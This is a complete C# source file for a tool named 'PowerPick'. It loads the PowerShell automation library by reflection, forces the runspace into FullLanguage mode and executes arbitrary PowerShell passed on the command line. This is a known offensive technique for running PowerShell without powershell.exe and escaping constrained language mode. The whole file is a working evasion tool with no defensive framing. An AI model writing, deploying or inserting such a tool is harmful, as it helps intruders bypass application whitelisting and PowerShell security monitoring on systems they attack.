using System;
using System.Collections;
using System.Reflection;
using System.Text;

class PowerPick
{
    static int Main(string[] args)
    {
        if (args.Length == 0)
        {
            Console.Error.WriteLine("No command specified");
            return 1;
        }

        string cmd = string.Join(" ", args);

        try
        {
            Assembly sma = null;
            string[] versions = new string[] { "3.0.0.0", "1.0.0.0" };
            foreach (string ver in versions)
            {
                try
                {
                    sma = Assembly.Load(
                        "System.Management.Automation, Version=" + ver +
                        ", Culture=neutral, PublicKeyToken=31bf3856ad364e35");
                    break;
                }
                catch { }
            }

            if (sma == null)
            {
                Console.Error.WriteLine("Failed to load System.Management.Automation");
                return 1;
            }

            Type rsFactory = sma.GetType("System.Management.Automation.Runspaces.RunspaceFactory");
            Type psType = sma.GetType("System.Management.Automation.PowerShell");
            Type issType = sma.GetType("System.Management.Automation.Runspaces.InitialSessionState");
            Type langMode = sma.GetType("System.Management.Automation.PSLanguageMode");

            object iss = issType.GetMethod("CreateDefault", Type.EmptyTypes).Invoke(null, null);
            issType.GetProperty("LanguageMode").SetValue(iss, Enum.Parse(langMode, "FullLanguage"), null);

            object rs = rsFactory.GetMethod("CreateRunspace", new Type[] { issType }).Invoke(null, new object[] { iss });
            rs.GetType().GetMethod("Open", Type.EmptyTypes).Invoke(rs, null);

            object ps = psType.GetMethod("Create", Type.EmptyTypes).Invoke(null, null);
            psType.GetProperty("Runspace").SetValue(ps, rs, null);
            psType.GetMethod("AddScript", new Type[] { typeof(string) }).Invoke(ps, new object[] { cmd });

            object results = psType.GetMethod("Invoke", Type.EmptyTypes).Invoke(ps, null);

            foreach (object obj in (IEnumerable)results)
            {
                if (obj != null) Console.WriteLine(obj.ToString());
            }

            object streams = psType.GetProperty("Streams").GetValue(ps, null);
            object errors = streams.GetType().GetProperty("Error").GetValue(streams, null);
            foreach (object err in (IEnumerable)errors)
            {
                Console.Error.WriteLine(err.ToString());
            }

            ((IDisposable)ps).Dispose();
            ((IDisposable)rs).Dispose();
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine(ex.Message);
            if (ex.InnerException != null)
                Console.Error.WriteLine(ex.InnerException.Message);
            return 1;
        }

        return 0;
    }
}
